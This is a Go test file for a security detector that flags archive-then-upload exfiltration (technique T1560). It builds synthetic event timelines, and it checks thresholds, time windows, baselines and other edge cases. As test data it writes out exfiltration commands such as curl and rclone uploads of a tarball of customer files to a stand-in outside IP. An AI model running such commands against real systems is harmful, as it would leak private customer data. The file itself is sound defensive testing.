package detect

import (
	"fmt"
	"path"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/graph"
)

// stage packs n files and uploads the archive; each step can be bent by the test.
type stage struct {
	files     int
	readGap   time.Duration
	upload    time.Duration // after the archive is made
	cmd       string
	uploader  string
	archiver  string
	dst       string
	connectIn time.Duration
	pid       int // the process that connects; 0 means the uploader
	readPID   int // the process that reads; 0 means the archiver
	baseline  string
}

func (s stage) apply(b *tb) {
	if s.files == 0 {
		s.files = 12
	}
	if s.readGap == 0 {
		s.readGap = time.Second
	}
	if s.upload == 0 {
		s.upload = 2 * time.Minute
	}
	if s.cmd == "" {
		s.cmd = "curl -T /tmp/c.tgz https://203.0.113.80/in"
	}
	if s.uploader == "" {
		s.uploader = "/usr/bin/curl"
	}
	if s.archiver == "" {
		s.archiver = "/bin/tar"
	}
	if s.dst == "" {
		s.dst = "203.0.113.80"
	}
	if s.connectIn == 0 {
		s.connectIn = time.Second
	}
	if s.baseline != "" {
		b.add(h(3), event.NetConn, event.Event{PID: 50, DstIP: s.baseline, DstPort: 443})
	}
	at := h(30)
	b.add(at, event.Exec, event.Event{PID: 600, Exe: s.archiver, Cmd: path.Base(s.archiver) + " czf /tmp/c.tgz /srv/app/customers", UID: "1002"})
	rp := 600
	if s.readPID != 0 {
		rp = s.readPID
	}
	for i := 0; i < s.files; i++ {
		b.add(at+time.Duration(i+1)*s.readGap, event.FileRead, event.Event{PID: rp, Path: fmt.Sprintf("/srv/app/customers/c%02d.csv", i)})
	}
	made := at + time.Duration(s.files+1)*s.readGap
	b.add(made, event.FileCreate, event.Event{PID: 600, Path: "/tmp/c.tgz"})
	b.add(made+s.upload, event.Exec, event.Event{PID: 601, Exe: s.uploader, Cmd: s.cmd, UID: "1002"})
	cp := 601
	if s.pid != 0 {
		cp = s.pid
	}
	b.add(made+s.upload+s.connectIn, event.NetConn, event.Event{PID: cp, DstIP: s.dst, DstPort: 443})
}

func TestArchiveAndUpload(t *testing.T) {
	b := newTB(t)
	stage{}.apply(b)
	f := one(t, b.run(), "archive-and-upload")
	if f.Severity != Medium || f.Stage != Exfil || f.Technique != "T1560" || f.Confidence < 0.6 || !f.Strong() || f.Host != "web1" {
		t.Fatalf("%+v", f)
	}
	if f.Attrs["archive"] != "/tmp/c.tgz" || f.Attrs["dst"] != "203.0.113.80" || f.Attrs["files"] != "12" || f.Count != 16 {
		t.Fatalf("%+v", f.Attrs)
	}
	for _, id := range []string{"e00000", "e00013", "e00014", "e00015"} {
		found := false
		for _, e := range f.Events {
			found = found || e == id
		}
		if !found {
			t.Errorf("the evidence lacks %s: %v", id, f.Events)
		}
	}
}

func TestArchiveAndUploadNeedsTheWholeChain(t *testing.T) {
	for name, s := range map[string]stage{
		"too few files":                     {files: 9},
		"an upload that is too late":        {upload: 31 * time.Minute},
		"an upload that does not name it":   {cmd: "curl -T /tmp/other.tgz https://203.0.113.80/in"},
		"a tool that is not an uploader":    {uploader: "/bin/cat", cmd: "cat /tmp/c.tgz"},
		"an archiver that is not":           {archiver: "/bin/cat"},
		"a different process connects":      {pid: 777},
		"to a host we run":                  {dst: "10.0.0.12"},
		"to a private address":              {dst: "192.168.1.9"},
		"to a destination used in baseline": {baseline: "203.0.113.80"},
		"a connection after the window":     {connectIn: 6 * time.Minute},
		"files read by someone else":        {readPID: 888},
		"slow reading":                      {readGap: 61 * time.Second},
		"an upload before the archive":      {upload: -time.Minute},
		"a connection before the upload":    {connectIn: -time.Second},
	} {
		b := newTB(t)
		s.apply(b)
		if got := only(b.run(), "archive-and-upload"); len(got) != 0 {
			t.Errorf("%s: %s", name, got[0].Summary)
		}
	}
}

func TestArchiveAndUploadBoundaries(t *testing.T) {
	for name, s := range map[string]stage{
		"exactly ten files":                {files: 10},
		"an upload just inside the window": {upload: 30 * time.Minute},
		"a connection just inside":         {connectIn: 5 * time.Minute},
		"another uploader":                 {uploader: "/usr/bin/rclone", cmd: "rclone copy /tmp/c.tgz remote:in"},
		"another archiver":                 {archiver: "/usr/bin/zip"},
	} {
		b := newTB(t)
		s.apply(b)
		if got := only(b.run(), "archive-and-upload"); len(got) != 1 {
			t.Errorf("%s: %d findings", name, len(got))
		}
	}
	b := newTB(t)
	stage{files: 10}.apply(b)
	if got := only(b.run(Config{ArchiveFiles: 11}), "archive-and-upload"); len(got) != 0 {
		t.Fatal("the threshold is set by the configuration")
	}
	b = newTB(t)
	stage{upload: 20 * time.Minute}.apply(b)
	if got := only(b.run(Config{UploadWindow: 10 * time.Minute}), "archive-and-upload"); len(got) != 0 {
		t.Fatal("the window is set by the configuration")
	}
}

func TestAnArchiveThatIsAlsoReadIsNotTheOutput(t *testing.T) {
	b := newTB(t)
	at := h(30)
	b.add(at, event.Exec, event.Event{PID: 600, Exe: "/bin/tar", Cmd: "tar tf /tmp/c.tgz"})
	for i := 0; i < 12; i++ {
		b.add(at+time.Duration(i+1)*time.Second, event.FileRead, event.Event{PID: 600, Path: fmt.Sprintf("/srv/%d", i)})
	}
	b.add(at+time.Minute, event.FileRead, event.Event{PID: 600, Path: "/tmp/c.tgz"})
	b.add(at+2*time.Minute, event.FileWrite, event.Event{PID: 600, Path: "/tmp/c.tgz"})
	b.add(at+3*time.Minute, event.Exec, event.Event{PID: 601, Exe: "/usr/bin/curl", Cmd: "curl -T /tmp/c.tgz https://203.0.113.80/in"})
	b.add(at+3*time.Minute+time.Second, event.NetConn, event.Event{PID: 601, DstIP: "203.0.113.80", DstPort: 443})
	if got := only(b.run(), "archive-and-upload"); len(got) != 0 {
		t.Fatal("a file the archiver also read is not what it made")
	}
}

func TestTwoArchivesAreTwoFindings(t *testing.T) {
	b := newTB(t)
	stage{}.apply(b)
	at := h(32)
	b.add(at, event.Exec, event.Event{PID: 700, Exe: "/bin/tar", Cmd: "tar czf /tmp/d.tgz /srv/app/orders"})
	for i := 0; i < 11; i++ {
		b.add(at+time.Duration(i+1)*time.Second, event.FileRead, event.Event{PID: 700, Path: fmt.Sprintf("/srv/app/orders/o%02d.csv", i)})
	}
	b.add(at+time.Minute, event.FileCreate, event.Event{PID: 700, Path: "/tmp/d.tgz"})
	b.add(at+2*time.Minute, event.Exec, event.Event{PID: 701, Exe: "/usr/bin/curl", Cmd: "curl -T /tmp/d.tgz https://203.0.113.81/in"})
	b.add(at+2*time.Minute+time.Second, event.NetConn, event.Event{PID: 701, DstIP: "203.0.113.81", DstPort: 443})
	fs := only(b.run(), "archive-and-upload")
	if len(fs) != 2 || fs[0].Attrs["archive"] != "/tmp/c.tgz" || fs[1].Attrs["archive"] != "/tmp/d.tgz" {
		t.Fatalf("%d findings", len(fs))
	}
}

func TestANightlyBackupToAKnownPlaceIsNotExfiltration(t *testing.T) {
	b := newTB(t)
	for d := 0; d < 3; d++ {
		at := time.Duration(d*24+2) * time.Hour
		b.add(at, event.Exec, event.Event{Host: "db1", PID: 300 + d, Exe: "/bin/tar", Cmd: "tar czf /var/backups/db.tgz /var/lib/db"})
		for i := 0; i < 30; i++ {
			b.add(at+time.Duration(i+1)*time.Second, event.FileRead, event.Event{Host: "db1", PID: 300 + d, Path: fmt.Sprintf("/var/lib/db/t%02d", i)})
		}
		b.add(at+time.Minute, event.FileCreate, event.Event{Host: "db1", PID: 300 + d, Path: "/var/backups/db.tgz"})
		b.add(at+2*time.Minute, event.Exec, event.Event{Host: "db1", PID: 400 + d, Exe: "/usr/bin/curl", Cmd: "curl -T /var/backups/db.tgz https://192.0.2.77/in"})
		b.add(at+2*time.Minute+time.Second, event.NetConn, event.Event{Host: "db1", PID: 400 + d, DstIP: "192.0.2.77", DstPort: 443})
	}
	if got := only(b.run(), "archive-and-upload"); len(got) != 0 {
		t.Fatalf("%s", got[0].Summary)
	}
}

func TestArchiveAndUploadIsPerHostAndPerDirection(t *testing.T) {
	// The upload runs on another host: it is another process, and not this archive.
	b := newTB(t)
	stage{}.apply(b)
	for i := range b.evs {
		if b.evs[i].Exe == "/usr/bin/curl" || b.evs[i].Kind == event.NetConn {
			b.evs[i].Host = "db1"
		}
	}
	if got := only(b.run(), "archive-and-upload"); len(got) != 0 {
		t.Error("an upload on another host is not this archive's upload")
	}
	// An inbound connection is not an upload.
	b = newTB(t)
	stage{}.apply(b)
	for i := range b.evs {
		if b.evs[i].Kind == event.NetConn {
			b.evs[i].Attrs = kv{"direction": "in"}
		}
	}
	if got := only(b.run(), "archive-and-upload"); len(got) != 0 {
		t.Error("an inbound connection is not an upload")
	}
}

func TestReadsBeforeTheArchiverStartedAreAnotherProcess(t *testing.T) {
	b := newTB(t)
	at := h(30)
	// An earlier process with the same ID read many files.
	for i := 0; i < 12; i++ {
		b.add(at-5*time.Minute+time.Duration(i)*time.Second, event.FileRead, event.Event{PID: 600, Path: fmt.Sprintf("/srv/old/%d", i)})
	}
	b.add(at, event.Exec, event.Event{PID: 600, Exe: "/bin/tar", Cmd: "tar czf /tmp/c.tgz /srv/x"})
	b.add(at+time.Second, event.FileRead, event.Event{PID: 600, Path: "/srv/x"})
	b.add(at+time.Minute, event.FileCreate, event.Event{PID: 600, Path: "/tmp/c.tgz"})
	b.add(at+2*time.Minute, event.Exec, event.Event{PID: 601, Exe: "/usr/bin/curl", Cmd: "curl -T /tmp/c.tgz https://203.0.113.80/in"})
	b.add(at+2*time.Minute+time.Second, event.NetConn, event.Event{PID: 601, DstIP: "203.0.113.80", DstPort: 443})
	if got := only(b.run(), "archive-and-upload"); len(got) != 0 {
		t.Fatal("reads before the archiver started were not its own")
	}
}

func TestAFileTheArchiverRewritesDoesNotHideTheArchive(t *testing.T) {
	b := newTB(t)
	stage{}.apply(b)
	// The archiver also rewrites a file it read, before it makes the archive.
	b.add(h(30)+time.Duration(5)*time.Second+time.Millisecond, event.FileWrite, event.Event{PID: 600, Path: "/srv/app/customers/c02.csv"})
	fs := only(b.run(), "archive-and-upload")
	if len(fs) != 1 || fs[0].Attrs["archive"] != "/tmp/c.tgz" {
		t.Fatalf("%d findings", len(fs))
	}
}

func TestARetriedUploadIsOneFinding(t *testing.T) {
	b := newTB(t)
	stage{}.apply(b)
	at := h(30) + 13*time.Second + 5*time.Minute
	b.add(at, event.Exec, event.Event{PID: 650, Exe: "/usr/bin/curl", Cmd: "curl -T /tmp/c.tgz https://203.0.113.80/in"})
	b.add(at+time.Second, event.NetConn, event.Event{PID: 650, DstIP: "203.0.113.80", DstPort: 443})
	if got := only(b.run(), "archive-and-upload"); len(got) != 1 {
		t.Fatalf("%d findings", len(got))
	}
}

func TestAnAddressWeRunIsNotOutside(t *testing.T) {
	b := newTB(t)
	stage{dst: "203.0.113.200"}.apply(b)
	evs := append([]event.Event(nil), b.evs...)
	evs = append(evs, event.Event{ID: "pad0", Time: t0, Kind: event.BackupSnapshot, Host: "pad"}, event.Event{ID: "pad1", Time: t0.Add(h(72)), Kind: event.BackupSnapshot, Host: "pad"})
	event.Sort(evs)
	own := map[string][]string{"web1": {"10.0.0.11"}, "edge1": {"203.0.113.200"}}
	for name, hs := range map[string]map[string][]string{"ours": own, "not ours": hosts} {
		got := only(Run(Input{Events: evs, Graph: graph.Build(evs, hs)}), "archive-and-upload")
		if (name == "ours") != (len(got) == 0) {
			t.Errorf("%s: %d findings", name, len(got))
		}
	}
}
